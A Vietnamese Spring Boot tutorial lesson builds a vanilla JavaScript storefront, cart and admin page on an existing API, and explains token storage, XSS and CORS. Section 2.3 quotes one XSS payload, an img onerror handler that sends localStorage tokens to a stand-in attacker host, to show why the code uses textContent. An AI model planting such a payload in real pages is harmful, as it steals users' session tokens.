# Bài 18: Trang bán hàng (Storefront)

> **Spring Boot · Căn bản · Bài 18/20**
>
> Mười bảy bài qua, khách hàng duy nhất của bạn là Postman. Hôm nay cửa hàng mở cửa thật: một trang web có sản phẩm, bộ lọc, giỏ hàng, đăng nhập, đặt hàng, và trang quản lý cho An. Chỉ dùng HTML, CSS và JavaScript thuần, đặt ngay trong project Spring Boot. Mục tiêu không phải trở thành lập trình viên giao diện, mà là **nhìn thấy đầu bên kia của API**, để hiểu vì sao mình đã thiết kế nó như vậy.

**Sau bài này bạn sẽ nắm được:**

- [x] Hiểu Spring Boot phục vụ file tĩnh ra sao
- [x] Gọi API từ trình duyệt bằng `fetch`, gửi kèm token
- [x] Biết cất token và giỏ hàng ở đâu, rủi ro là gì
- [x] Chống XSS khi hiện dữ liệu ra màn hình
- [x] Hiểu CORS và cấu hình khi giao diện nằm ở nơi khác

**Bản đồ bài học:**

```mermaid
mindmap
  root((Trang bán hàng))
    File tĩnh
      Thư mục static
      Không qua controller
    Gọi API
      fetch
      Gắn token
      Đọc lỗi
    Lưu ở trình duyệt
      Token
      Giỏ chỉ có mã
    An toàn
      XSS
      Giấu nút không phải bảo mật
    CORS
      Khác nguồn
      Hỏi trước
```

> [!TIP]
> **Cách học (và cách dạy) bài này hiệu quả:**
> 1. Mở **F12**, tab **Network**, rồi bấm mọi thứ trên trang. Mỗi cú bấm là một request bạn đã tự viết ở các bài trước.
> 2. Không rành JavaScript cũng làm được: chép từng file, chạy, rồi đọc phần giải thích. Quan trọng là chỗ nó **chạm** vào API.
> 3. Khi dạy, chiếu tab Network cạnh cửa sổ log của máy chủ, cho lớp thấy hai đầu của cùng một request, cùng một mã theo dõi.

> [!NOTE]
> **Kiến thức cần có trước:** [Bài 6: HTTP](./06-http-and-rest.md), [Bài 16: JWT](./16-security-and-jwt.md), biết sơ HTML.
>
> **Về kết quả trong bài:** mọi lệnh và mọi kết quả đều chạy thật với đúng code trong bài, bằng **Spring Boot 4.2.1** (Spring Framework 7.1), JDK 21, MySQL 8. Các hình chụp màn hình là trang thật, mở bằng Chrome.

---

## Mục lục

**[Trước khi bắt đầu: câu chuyện, từ mới, project đang ở đâu](#trước-khi-bắt-đầu)**

1. [Ai gửi trang web cho trình duyệt?](#1-ai-gửi-trang-web-cho-trình-duyệt)
2. [Trình duyệt nhớ gì, và nhớ ở đâu?](#2-trình-duyệt-nhớ-gì-và-nhớ-ở-đâu)
3. [Thực hành: khung trang](#3-thực-hành-khung-trang)
4. [Thực hành: api.js, nơi duy nhất nói chuyện với máy chủ](#4-thực-hành-apijs-nơi-duy-nhất-nói-chuyện-với-máy-chủ)
5. [Thực hành: trang mua hàng](#5-thực-hành-trang-mua-hàng)
6. [Thực hành: trang quản lý](#6-thực-hành-trang-quản-lý)
7. [Khi giao diện nằm ở nơi khác: CORS](#7-khi-giao-diện-nằm-ở-nơi-khác-cors)
8. [Nhìn lại và lưu](#8-nhìn-lại-và-lưu)
9. [Đoán kết quả](#9-đoán-kết-quả)
10. [Lỗi thường gặp](#10-lỗi-thường-gặp)
11. [Tóm tắt nhanh](#11-tóm-tắt-nhanh)
12. [Bài tập thực hành](#12-bài-tập-thực-hành)
13. [Câu hỏi ôn tập](#13-câu-hỏi-ôn-tập)

---

## Trước khi bắt đầu

### Câu chuyện mở đầu

Kho hàng ngăn nắp, sổ sách đúng, bảo vệ chỉnh tề. Nhưng khách đứng ngoài đường nhìn vào chỉ thấy bức tường xám. An chưa có **mặt tiền**.

Bình đi ngang: "Anh bán gì vậy?" An nói vọng ra: "Gửi `GET /api/products?categoryId=1&sort=PRICE_ASC` là biết." Bình đi luôn.

An dựng một ô kính trưng bày, treo bảng giá, để sẵn giỏ, đặt quầy tính tiền. **Bên trong không đổi gì cả.** Mặt tiền chỉ làm một việc: nghe khách nói tiếng người, dịch sang tiếng của kho, rồi dịch câu trả lời lại cho khách.

![Mặt tiền cửa hàng: khách nhìn ô kính và bấm nút, phía sau là các request đi vào kho rồi JSON đi ra](https://raw.githubusercontent.com/Winhmm/internship-interview-prep/assets/spring-boot/shop-18-story.png)

Mặt tiền là **frontend**. Nó chạy **trên máy của khách**, không phải trên máy của bạn. Đó là lý do nó không giữ được bí mật nào, và không được tin.

### Từ mới trong bài

Chưa cần học thuộc. Khi đọc gặp từ lạ thì quay lại đây tra:

| Từ | Nghĩa đơn giản | Giống như trong đời thường |
| :--- | :--- | :--- |
| **Static file** (file tĩnh) | File gửi nguyên cho trình duyệt: HTML, CSS, JS, ảnh | Tờ rơi in sẵn |
| **`fetch`** | Hàm của trình duyệt để gửi request | Người chạy việc |
| **DOM** | Trang web dưới dạng cây object, JavaScript sửa được | Các món trong ô kính |
| **localStorage** | Ngăn nhỏ trong trình duyệt, tắt máy vẫn còn | Ngăn kéo ở nhà khách |
| **XSS** | Nhét được mã chạy vào trang của người khác | Dán bùa lên tờ rơi của quán |
| **Origin** (nguồn) | Giao thức, tên miền, cổng ghép lại | Địa chỉ nhà |
| **CORS** | Luật của trình duyệt khi trang ở nguồn này gọi API ở nguồn khác | Gọi hàng từ nhà khác phải có giấy của chủ nhà |

### Project đang ở đâu?

| | |
| :--- | :--- |
| **Trước bài này** | API đầy đủ, chỉ dùng được bằng Postman |
| **Sau bài này** | Mở `http://localhost:8080` là mua hàng được, An có trang quản lý |

### Nên đọc mục nào trước?

Bài khá dài, **không cần đọc hết trong một lần**:

| Lượt đọc | Các mục | Đọc xong bạn sẽ |
| :--- | :--- | :--- |
| **Lần đầu** | 1, 3, 4, 5 | Có trang bán hàng chạy được |
| **Lần hai** | 2, 6 | Hiểu chỗ cất token, trang quản lý |
| **Khi ôn phỏng vấn** | 2, 7, 9 | Trả lời câu hỏi về XSS, CORS |

Lượt nào cũng nên đọc **Tóm tắt nhanh** ở cuối bài và thử trả lời vài câu hỏi ôn tập. Học xong, hãy tự làm [bài tập thực hành](#12-bài-tập-thực-hành).

---

## 1. Ai gửi trang web cho trình duyệt?

Bạn đặt file vào `src/main/resources/static`, Spring Boot gửi nó đi, không cần controller:

| File | Địa chỉ |
| :--- | :--- |
| `static/index.html` | `http://localhost:8080/` |
| `static/style.css` | `http://localhost:8080/style.css` |
| `static/admin.html` | `http://localhost:8080/admin.html` |

Từ đó trở đi, máy chủ và trình duyệt chỉ nói chuyện bằng JSON:

```mermaid
sequenceDiagram
    participant B as Trình duyệt
    participant S as Spring Boot
    B->>S: GET /
    S-->>B: index.html (khung trống)
    B->>S: GET /style.css, /api.js, /shop.js
    S-->>B: các file tĩnh
    Note over B: shop.js bắt đầu chạy
    B->>S: GET /api/products
    S-->>B: JSON
    Note over B: tạo các ô sản phẩm từ JSON
```

Khung trang đến trước, dữ liệu đến sau. Cách này gọi là *client-side rendering*. Cách còn lại là máy chủ ghép sẵn dữ liệu vào HTML rồi mới gửi, xem [Spring MVC và Thymeleaf](../web/01-spring-mvc-and-thymeleaf.md).

Trong `SecurityConfig` ở bài 16, dòng cuối `anyRequest().permitAll()` chính là để dành cho những file này.

---

## 2. Trình duyệt nhớ gì, và nhớ ở đâu?

### 2.1. Giỏ hàng

Giỏ hàng nằm ở **trình duyệt**, trong `localStorage`, dưới dạng đơn giản nhất có thể:

```json
{ "2": 1, "14": 2 }
```

Mã sản phẩm và số lượng. **Không có tên, không có giá.** Mỗi lần mở giỏ, trang gọi `POST /api/checkout/preview` để hỏi máy chủ giá hiện tại. Giờ bạn thấy vì sao API đó ra đời từ bài 8: khách để giỏ ba ngày rồi quay lại, giá phải là giá của hôm nay.

### 2.2. Token cất ở đâu?

| Nơi | Ưu | Nhược |
| :--- | :--- | :--- |
| **`localStorage`** | Đơn giản, tự gắn vào header, không lo CSRF | JavaScript **nào** chạy trên trang cũng đọc được, kể cả mã độc |
| Cookie `HttpOnly` | JavaScript không đọc được | Trình duyệt tự gửi, phải chống CSRF |
| Biến trong bộ nhớ | An toàn hơn | Tải lại trang là mất |

Ta chọn `localStorage` để học cho rõ, và vì API dùng header `Authorization`. Đổi lại phải làm thật kỹ một việc: **không để mã lạ chạy được trên trang**.

### 2.3. XSS

An thuê người nhập hàng. Người đó đặt tên sản phẩm là:

```text
<img src=x onerror="fetch('https://ke-xau.vn/?t=' + localStorage.token)">
```

Nếu trang hiện tên bằng `div.innerHTML = product.name`, trình duyệt thấy một thẻ ảnh, tải hỏng, chạy `onerror`, và **token của mọi khách xem trang bay đi**. Lỗ hổng này tên là XSS.

Cách chữa: đưa dữ liệu vào trang bằng `textContent`. Trình duyệt hiểu đó là **chữ**, không phải thẻ. Trong code dưới đây, mọi thứ đi qua một hàm nhỏ tên `el`, và không có dòng `innerHTML` nào.

---

## 3. Thực hành: khung trang

### 3.1. Bước 1: HTML

Trong `src/main/resources`, tạo thư mục `static`.

**Tạo file** `src/main/resources/static/index.html`:

```html
<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>An Shop</title>
    <link rel="stylesheet" href="/style.css">
</head>
<body>
<header>
    <a class="logo" href="#products">An Shop</a>
    <nav>
        <a href="#products">Sản phẩm</a>
        <a href="#cart">Giỏ hàng (<span id="cart-count">0</span>)</a>
        <a href="#orders">Đơn của tôi</a>
        <a href="/admin.html" id="admin-link" hidden>Quản lý</a>
    </nav>
    <div id="account"></div>
</header>

<p id="message" role="status" hidden></p>

<main>
    <section id="products">
        <form id="filter">
            <input name="keyword" type="search" placeholder="Tìm sản phẩm" maxlength="100">
            <select name="categoryId"><option value="">Mọi danh mục</option></select>
            <input name="maxPrice" type="number" min="0" step="1000" placeholder="Giá tối đa">
            <select name="sort">
                <option value="NEWEST">Mới nhất</option>
                <option value="PRICE_ASC">Giá thấp trước</option>
                <option value="PRICE_DESC">Giá cao trước</option>
                <option value="NAME">Theo tên</option>
            </select>
            <label><input name="inStock" type="checkbox" value="true"> Còn hàng</label>
        </form>
        <div id="product-list" class="grid"></div>
        <div id="pager"></div>
    </section>

    <section id="cart" hidden>
        <h1>Giỏ hàng</h1>
        <div id="cart-lines"></div>
        <form id="checkout" hidden>
            <label>Cách giao hàng <select name="shippingMethod"></select></label>
            <label>Người nhận <input name="customerName" required maxlength="100"></label>
            <label>Số điện thoại <input name="phone" required placeholder="0901234567"></label>
            <label>Địa chỉ <input name="address" required maxlength="300"></label>
            <p id="total"></p>
            <button>Đặt hàng</button>
        </form>
    </section>

    <section id="orders" hidden>
        <h1>Đơn của tôi</h1>
        <div id="order-list"></div>
    </section>

    <section id="login" hidden>
        <h1>Đăng nhập</h1>
        <form id="login-form">
            <label id="name-row" hidden>Tên <input name="name" maxlength="100"></label>
            <label>Email <input name="email" type="email" required></label>
            <label>Mật khẩu <input name="password" type="password" required></label>
            <button>Đăng nhập</button>
            <a href="#" id="switch">Chưa có tài khoản? Đăng ký</a>
        </form>
    </section>
</main>

<script type="module" src="/shop.js"></script>
</body>
</html>
```

Bốn `section`, mỗi lúc chỉ hiện một. Phần sau dấu `#` trên địa chỉ quyết định hiện cái nào.

### 3.2. Bước 2: CSS

**Tạo file** `src/main/resources/static/style.css`:

```css
* { box-sizing: border-box; }
[hidden] { display: none !important; }

body { margin: 0; font: 16px/1.5 system-ui, sans-serif; color: #1f2937; background: #f5f6f8; }
main { max-width: 1080px; margin: 0 auto; padding: 24px 16px 60px; }
h1 { font-size: 24px; margin: 0 0 16px; }
a { color: #1d4ed8; text-decoration: none; }

header { display: flex; gap: 24px; align-items: center; padding: 14px 24px; background: #fff; border-bottom: 1px solid #e5e7eb; }
header nav { display: flex; gap: 18px; flex: 1; flex-wrap: wrap; }
.logo { font-weight: 700; font-size: 20px; color: #111827; }

input, select, button { font: inherit; padding: 8px 12px; border: 1px solid #cbd5e1; border-radius: 8px; background: #fff; }
button { background: #1d4ed8; color: #fff; border: 0; cursor: pointer; }
button:disabled { background: #9ca3af; cursor: default; }
button.plain { background: #eef2f7; color: #1f2937; }

#filter { display: flex; flex-wrap: wrap; gap: 10px; align-items: center; margin-bottom: 20px; }
#filter input[type=search] { flex: 1; min-width: 180px; }
#message { max-width: 1048px; margin: 16px auto 0; padding: 10px 16px; border-radius: 8px; background: #dcfce7; }
#message.error { background: #fee2e2; }

.grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(220px, 1fr)); gap: 16px; }
.card { background: #fff; border-radius: 12px; padding: 14px; display: flex; flex-direction: column; gap: 6px; }
.card .photo { height: 140px; border-radius: 8px; background: #e8edf5; display: grid; place-items: center; color: #64748b; overflow: hidden; }
.card .photo img { width: 100%; height: 100%; object-fit: cover; }
.card .name { font-weight: 600; }
.card .small, .small { color: #64748b; font-size: 14px; }
.card .price { font-size: 18px; font-weight: 700; color: #b91c1c; margin-top: auto; }

#pager { display: flex; gap: 8px; align-items: center; justify-content: center; margin-top: 20px; }
table { width: 100%; border-collapse: collapse; background: #fff; border-radius: 12px; overflow: hidden; }
th, td { text-align: left; padding: 10px 14px; border-bottom: 1px solid #eef1f5; }
td.num, th.num { text-align: right; }

#checkout, #login-form { display: grid; gap: 12px; max-width: 460px; background: #fff; padding: 20px; border-radius: 12px; margin-top: 20px; }
#checkout label, #login-form label { display: grid; gap: 4px; }
.bars { display: flex; gap: 10px; align-items: flex-end; height: 180px; background: #fff; border-radius: 12px; padding: 16px; margin-bottom: 24px; }
.bars div { flex: 1; text-align: center; font-size: 13px; color: #64748b; }
.bars i { display: block; background: #1d4ed8; border-radius: 6px 6px 0 0; margin-bottom: 6px; }
```

---

## 4. Thực hành: `api.js`, nơi duy nhất nói chuyện với máy chủ

**Tạo file** `src/main/resources/static/api.js`:

```javascript
// Người đang đăng nhập: { token, userId, name, role }, hoặc null
export const session = {
    get: () => JSON.parse(localStorage.getItem('session')),
    set: value => localStorage.setItem('session', JSON.stringify(value)),
    clear: () => localStorage.removeItem('session'),
};

// Mọi lời gọi API đều đi qua đây
export async function api(path, { method = 'GET', body } = {}) {
    const headers = {};
    if (session.get()) {
        headers['Authorization'] = 'Bearer ' + session.get().token;     // (1) đeo vòng tay
    }
    if (body && !(body instanceof FormData)) {
        headers['Content-Type'] = 'application/json';                   // (2) FormData thì để trình duyệt tự ghi
        body = JSON.stringify(body);
    }
    const response = await fetch(path, { method, headers, body });
    if (response.status === 204) {
        return null;                                                    // (3) thân rỗng, đừng đọc JSON
    }
    const data = await response.json();
    if (response.ok) {
        return data;
    }
    if (response.status === 401 && session.get()) {                     // (4) vòng tay hết hạn
        session.clear();
        location.hash = '#login';
    }
    const problems = data.errors ? ': ' + Object.values(data.errors).join('. ') : '';
    throw new Error((data.detail ?? data.title) + problems);            // (5) khuôn Problem Details của bài 12
}

// Tạo phần tử HTML. Chữ luôn được đưa vào dưới dạng CHỮ, không bao giờ thành thẻ.
export function el(tag, props = {}, ...children) {
    const node = Object.assign(document.createElement(tag), props);
    node.append(...children.filter(child => child !== null));           // append(chuỗi) tạo ra text, an toàn với XSS
    return node;
}

export const money = amount => amount.toLocaleString('vi-VN') + ' đ';

export function say(text, isError = false) {
    const box = document.getElementById('message');
    box.textContent = text;
    box.className = isError ? 'error' : '';
    box.hidden = false;
    clearTimeout(say.timer);
    say.timer = setTimeout(() => box.hidden = true, 5000);
}
```

Đây là file đáng đọc nhất bài, vì mỗi dòng là hệ quả của một quyết định ở phía máy chủ:

| Số | Vì sao |
| :---: | :--- |
| 1 | Bài 16: máy chủ không nhớ ai cả, nên **mỗi** request phải tự mang token |
| 2 | Bài 7: `@RequestBody` cần `Content-Type: application/json`, thiếu là 415 |
| 3 | Bài 7: `DELETE` trả 204, không có thân |
| 4 | Bài 16: token hết hạn sau 2 giờ, phải đưa khách về trang đăng nhập |
| 5 | Bài 12: mọi lỗi **cùng một khuôn**, nên chỉ cần viết một lần ở đây. Nếu mỗi API báo lỗi một kiểu thì đoạn này sẽ dài gấp mười |

`fetch` có một điểm lạ: nhận mã 404 hay 500 nó **không** coi là lỗi, chỉ khi mất mạng mới ném exception. Vì vậy phải tự kiểm tra `response.ok`.

---

## 5. Thực hành: trang mua hàng

### 5.1. Sản phẩm

**Tạo file** `src/main/resources/static/shop.js`:

```javascript
import { api, el, money, say, session } from './api.js';

const $ = selector => document.querySelector(selector);

// ---------- Sản phẩm ----------
let page = 1;

async function loadProducts() {
    const params = new URLSearchParams({ page, size: 8 });
    for (const [name, value] of new FormData($('#filter'))) {
        if (value) params.set(name, value);                     // ô nào trống thì không gửi
    }
    const result = await api('/api/products?' + params);
    $('#product-list').replaceChildren(...result.items.map(productCard));
    $('#pager').replaceChildren(
        el('button', { className: 'plain', disabled: page <= 1, onclick: () => goTo(page - 1) }, 'Trước'),
        el('span', {}, `Trang ${page}/${Math.max(result.totalPages, 1)}, ${result.totalItems} sản phẩm`),
        el('button', { className: 'plain', disabled: page >= result.totalPages, onclick: () => goTo(page + 1) }, 'Sau'));
}

function productCard(p) {
    const photo = p.imageUrl ? el('img', { src: p.imageUrl, alt: p.name }) : p.category.name;
    return el('article', { className: 'card' },
        el('div', { className: 'photo' }, photo),
        el('div', { className: 'name' }, p.name),
        el('div', { className: 'small' }, p.available ? `Còn ${p.stock} cái` : 'Hết hàng'),
        el('div', { className: 'price' }, money(p.price)),
        el('button', { disabled: !p.available, onclick: () => addToCart(p) }, 'Thêm vào giỏ'));
}

function goTo(number) {
    page = number;
    return loadProducts().catch(showError);
}

const showError = error => say(error.message, true);

$('#filter').addEventListener('input', () => {
    clearTimeout(loadProducts.timer);
    loadProducts.timer = setTimeout(() => goTo(1), 300);        // đợi khách ngừng gõ rồi mới hỏi
});
$('#filter').addEventListener('submit', event => event.preventDefault());
```

Ba chi tiết hay:

- **`FormData` của bộ lọc khớp đúng tên với `ProductFilter`** ở bài 14. Thêm một ô lọc trong HTML với đúng `name` là chạy, không sửa JavaScript.
- **Đợi 300 mili giây** sau phím cuối. Không có nó thì gõ "bàn phím" là tám request.
- Nút của món hết hàng bị khóa. Nhưng đó chỉ là lịch sự, người chặn thật là `takeStock` ở bài 13.

### 5.2. Giỏ hàng và đặt hàng

Thêm tiếp vào cuối `shop.js`:

```javascript
// ---------- Giỏ hàng: chỉ giữ { mã sản phẩm: số lượng } ----------
const cart = {
    read: () => JSON.parse(localStorage.getItem('cart') ?? '{}'),
    write(items) {
        localStorage.setItem('cart', JSON.stringify(items));
        this.showCount();
    },
    set(id, quantity) {
        const items = this.read();
        if (quantity > 0) items[id] = quantity; else delete items[id];
        this.write(items);
    },
    items() {
        return Object.entries(this.read()).map(([id, quantity]) => ({ productId: Number(id), quantity }));
    },
    showCount() {
        $('#cart-count').textContent = this.items().reduce((sum, item) => sum + item.quantity, 0);
    },
};

function addToCart(product) {
    cart.set(product.id, (cart.read()[product.id] ?? 0) + 1);
    say(`Đã thêm ${product.name} vào giỏ`);
}

async function loadCart() {
    const items = cart.items();
    $('#checkout').hidden = items.length === 0;
    if (items.length === 0) {
        $('#cart-lines').replaceChildren(el('p', {}, 'Giỏ hàng đang trống.'));
        return;
    }
    const select = $('#checkout').shippingMethod;
    if (select.options.length === 0) {                          // lần đầu: hỏi máy chủ có những cách giao nào
        const options = await api('/api/shipping/options?subtotal=0');
        select.replaceChildren(...options.map(o => el('option', { value: o.method }, o.label)));
        select.value = 'standard';
    }
    // giá, tổng tiền, phí giao: MÁY CHỦ tính, trang chỉ hiện ra
    const preview = await api('/api/checkout/preview', { method: 'POST', body: { items, shippingMethod: select.value } });
    $('#cart-lines').replaceChildren(table(['Sản phẩm', 'Đơn giá', 'Số lượng', 'Thành tiền'],
        preview.lines.map(line => [line.name, money(line.unitPrice), quantityInput(line), money(line.amount)])));
    $('#total').textContent = `Tiền hàng ${money(preview.subtotal)}, phí giao ${money(preview.shippingFee)}, `
        + `tổng cộng ${money(preview.total)}`;
}

function quantityInput(line) {
    return el('input', {
        type: 'number', min: 0, max: 99, value: line.quantity, style: 'width: 80px',
        onchange: event => { cart.set(line.productId, Number(event.target.value)); loadCart().catch(showError); },
    });
}

function table(headers, rows) {
    return el('table', {}, el('tr', {}, ...headers.map(h => el('th', {}, h))),
        ...rows.map(cells => el('tr', {}, ...cells.map(cell => el('td', {}, cell)))));
}

$('#checkout').shippingMethod.addEventListener('change', () => loadCart().catch(showError));

$('#checkout').addEventListener('submit', async event => {
    event.preventDefault();                                     // đừng tải lại trang
    if (!session.get()) {
        location.hash = '#login';
        return say('Bạn cần đăng nhập để đặt hàng', true);
    }
    const button = event.submitter;
    button.disabled = true;                                     // bấm hai lần cũng chỉ một đơn
    try {
        const form = Object.fromEntries(new FormData(event.target));
        const order = await api('/api/orders', { method: 'POST', body: { ...form, items: cart.items() } });
        cart.write({});
        say(`Đã đặt đơn số ${order.id}, tổng ${money(order.total)}`);
        location.hash = '#orders';
    } catch (error) {
        showError(error);
    } finally {
        button.disabled = false;
    }
});
```

`{ ...form, items: cart.items() }` tạo ra đúng khuôn `PlaceOrderRequest`: các ô trong form trùng tên với các thành phần của `record`.

### 5.3. Tài khoản, đơn hàng, chuyển trang

Thêm vào cuối file `shop.js`:

```javascript
// ---------- Tài khoản ----------
let registering = false;

function showAccount() {
    const user = session.get();
    $('#admin-link').hidden = user?.role !== 'ADMIN';           // giấu cho gọn, KHÔNG phải để bảo mật
    $('#account').replaceChildren(user
        ? el('span', {}, `Chào ${user.name} `, el('button', { className: 'plain', onclick: logout }, 'Đăng xuất'))
        : el('a', { href: '#login' }, 'Đăng nhập'));
}

function logout() {
    session.clear();
    showAccount();
    location.hash = '#products';
}

$('#switch').addEventListener('click', event => {
    event.preventDefault();
    registering = !registering;
    $('#name-row').hidden = !registering;
    $('#login h1').textContent = $('#login-form button').textContent = registering ? 'Đăng ký' : 'Đăng nhập';
    event.target.textContent = registering ? 'Đã có tài khoản? Đăng nhập' : 'Chưa có tài khoản? Đăng ký';
});

$('#login-form').addEventListener('submit', async event => {
    event.preventDefault();
    try {
        const body = Object.fromEntries(new FormData(event.target));
        session.set(await api(registering ? '/api/auth/register' : '/api/auth/login', { method: 'POST', body }));
        event.target.reset();
        showAccount();
        location.hash = cart.items().length ? '#cart' : '#products';
    } catch (error) {
        showError(error);
    }
});

// ---------- Đơn của tôi ----------
const STATUS = {
    PENDING: 'Chờ xác nhận', CONFIRMED: 'Đã xác nhận', SHIPPING: 'Đang giao', COMPLETED: 'Đã nhận', CANCELLED: 'Đã hủy',
};

async function loadOrders() {
    if (!session.get()) {
        location.hash = '#login';
        return;
    }
    const result = await api('/api/orders');
    $('#order-list').replaceChildren(result.items.length === 0
        ? el('p', {}, 'Bạn chưa có đơn nào.')
        : table(['Đơn', 'Ngày đặt', 'Tổng tiền', 'Trạng thái', ''], result.items.map(o => [
            '#' + o.id, new Date(o.createdAt).toLocaleString('vi-VN'), money(o.total), STATUS[o.status],
            ['PENDING', 'CONFIRMED'].includes(o.status)
                ? el('button', { className: 'plain', onclick: () => cancelOrder(o.id) }, 'Hủy đơn') : ''])));
}

async function cancelOrder(id) {
    try {
        await api(`/api/orders/${id}/cancel`, { method: 'POST' });
        say(`Đã hủy đơn ${id}`);
        await loadOrders();
    } catch (error) {
        showError(error);
    }
}

// ---------- Chuyển trang theo phần sau dấu # ----------
const PAGES = { '#products': loadProducts, '#cart': loadCart, '#orders': loadOrders, '#login': async () => {} };

function show() {
    const hash = location.hash in PAGES ? location.hash : '#products';
    document.querySelectorAll('main > section').forEach(section => section.hidden = '#' + section.id !== hash);
    PAGES[hash]().catch(showError);
}

window.addEventListener('hashchange', show);

api('/api/categories').then(list => $('#filter').categoryId.append(
    ...list.map(c => el('option', { value: c.id }, c.name)))).catch(showError);
showAccount();
cart.showCount();
show();
```

### 5.4. Mở cửa

**Trả về `200 OK`:**

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=UTF-8

<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>An Shop</title>
...
```

Mở `http://localhost:8080` (hình chụp sau khi An đã tải ảnh cho phần lớn sản phẩm, món nào chưa có ảnh thì hiện tên danh mục):

![Trang chủ An Shop: thanh tìm kiếm, bộ lọc và lưới sản phẩm có giá](https://raw.githubusercontent.com/Winhmm/internship-interview-prep/assets/spring-boot/shop-18-home.png)

Thêm vài món vào giỏ, đăng nhập bằng `binh@shop.vn` / `binh1234`, rồi mở giỏ hàng:

![Giỏ hàng với bảng các món, ô số lượng, cách giao hàng và tổng tiền do máy chủ tính](https://raw.githubusercontent.com/Winhmm/internship-interview-prep/assets/spring-boot/shop-18-cart.png)

Thử những việc này và nhìn tab **Network** cùng log của máy chủ:

1. Gõ `chuot` vào ô tìm kiếm. Mấy request?
2. Đổi cách giao hàng. Tổng tiền đổi, ai tính?
3. Nhập số điện thoại `123` rồi đặt hàng. Lời nhắn lỗi đến từ đâu?
4. Đặt 99 cái màn hình 24 inch.
5. Sửa `cart` trong `localStorage` (tab **Application**) thành `{"1": -5}` rồi tải lại trang giỏ hàng.

Cả năm trường hợp đều được máy chủ xử lý đúng, mà bạn không viết thêm dòng nào ở phía máy chủ.

---

## 6. Thực hành: trang quản lý

**Tạo file** `src/main/resources/static/admin.html`:

```html
<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Quản lý An Shop</title>
    <link rel="stylesheet" href="/style.css">
</head>
<body>
<header>
    <a class="logo" href="/">An Shop</a>
    <nav><b>Trang quản lý</b></nav>
    <a href="/">Về cửa hàng</a>
</header>
<p id="message" role="status" hidden></p>
<main>
    <h1>Doanh thu 7 ngày: <span id="revenue"></span></h1>
    <div class="bars" id="bars"></div>
    <h1>Đơn hàng</h1>
    <table id="orders"></table>
    <h1 style="margin-top: 28px">Đổi ảnh sản phẩm</h1>
    <form id="image-form">
        <select name="productId"></select>
        <input name="file" type="file" accept="image/png,image/jpeg" required>
        <button>Tải lên</button>
    </form>
</main>
<script type="module" src="/admin.js"></script>
</body>
</html>
```

**Tạo file** `src/main/resources/static/admin.js`:

```javascript
import { api, el, money, say } from './api.js';

const $ = selector => document.querySelector(selector);
const showError = error => say(error.message, true);

// Từ trạng thái này được bấm sang trạng thái nào. Máy chủ vẫn là nơi quyết định cuối cùng.
const NEXT = {
    PENDING: { CONFIRMED: 'Xác nhận', CANCELLED: 'Hủy' },
    CONFIRMED: { SHIPPING: 'Giao hàng', CANCELLED: 'Hủy' },
    SHIPPING: { COMPLETED: 'Đã giao' },
};

async function loadRevenue() {
    const report = await api('/api/reports/revenue');
    const max = Math.max(...report.days.map(day => day.revenue), 1);
    $('#revenue').textContent = `${money(report.revenue)}, ${report.orders} đơn`;
    $('#bars').replaceChildren(...report.days.map(day => el('div', { title: money(day.revenue) },
        el('i', { style: `height: ${Math.round(120 * day.revenue / max)}px` }),
        day.date.slice(5).split('-').reverse().join('/'))));
}

async function loadOrders() {
    const result = await api('/api/admin/orders');
    const row = o => el('tr', {},
        el('td', {}, '#' + o.id), el('td', {}, o.customerName), el('td', {}, money(o.total)), el('td', {}, o.status),
        el('td', {}, ...Object.entries(NEXT[o.status] ?? {}).flatMap(([status, label]) =>
            [el('button', { className: 'plain', onclick: () => change(o.id, status) }, label), ' '])));
    $('#orders').replaceChildren(
        el('tr', {}, ...['Đơn', 'Khách', 'Tổng tiền', 'Trạng thái', ''].map(h => el('th', {}, h))),
        ...result.items.map(row));
}

async function change(id, status) {
    try {
        await api(`/api/orders/${id}/status`, { method: 'PATCH', body: { status } });
        await Promise.all([loadOrders(), loadRevenue()]);
    } catch (error) {
        showError(error);
    }
}

$('#image-form').addEventListener('submit', async event => {
    event.preventDefault();
    const form = new FormData(event.target);
    const id = form.get('productId');
    form.delete('productId');                                   // chỉ gửi file
    try {
        await api(`/api/products/${id}/image`, { method: 'POST', body: form });
        say('Đã đổi ảnh');
    } catch (error) {
        showError(error);
    }
});

Promise.all([loadRevenue(), loadOrders()]).catch(showError);
api('/api/products?size=50&sort=NAME').then(result => $('#image-form').productId.append(
    ...result.items.map(p => el('option', { value: p.id }, p.name)))).catch(showError);
```

Đăng nhập bằng `an@shop.vn` / `quanly123`, trên thanh đầu trang hiện thêm chữ **Quản lý**:

![Trang quản lý: biểu đồ cột doanh thu bảy ngày, bảng đơn hàng với các nút đổi trạng thái, ô tải ảnh](https://raw.githubusercontent.com/Winhmm/internship-interview-prep/assets/spring-boot/shop-18-admin.png)

**Bình gõ thẳng `/admin.html` thì sao?** Trang mở ra được, vì nó chỉ là một file tĩnh, ai cũng tải được. Nhưng mọi ô đều trống và có dòng báo lỗi: các API phía sau trả 403. Đó là điều cần nhớ nhất bài: **giấu nút là cho gọn, khóa API mới là bảo mật.**

---

## 7. Khi giao diện nằm ở nơi khác: CORS

### 7.1. Vấn đề

Nhóm bạn có người làm giao diện bằng React, chạy ở `http://localhost:5173`, gọi API ở `http://localhost:8080`. Cổng khác nhau nghĩa là **khác nguồn** (origin). Trình duyệt chặn lại với dòng chữ đỏ nổi tiếng: *blocked by CORS policy*.

Vì sao trình duyệt khó tính vậy? Bạn đang đăng nhập ngân hàng ở một tab, và mở một trang lạ ở tab khác. Không có luật này, JavaScript của trang lạ có thể gọi API ngân hàng **bằng danh nghĩa của bạn** rồi đọc kết quả.

Luật là: trang ở nguồn A muốn đọc câu trả lời từ nguồn B thì **B phải nói rõ là cho phép A**, bằng header `Access-Control-Allow-Origin`. Với request có header `Authorization`, trình duyệt còn hỏi trước một câu bằng method `OPTIONS`, gọi là *preflight*:

```http
OPTIONS http://localhost:8080/api/orders
Origin: http://localhost:5173
Access-Control-Request-Method: GET
Access-Control-Request-Headers: authorization
```

**Trả về `401 Unauthorized`:**

```json
{"detail": "Bạn cần đăng nhập để làm việc này", "status": 401, "title": "Chưa đăng nhập"}
```

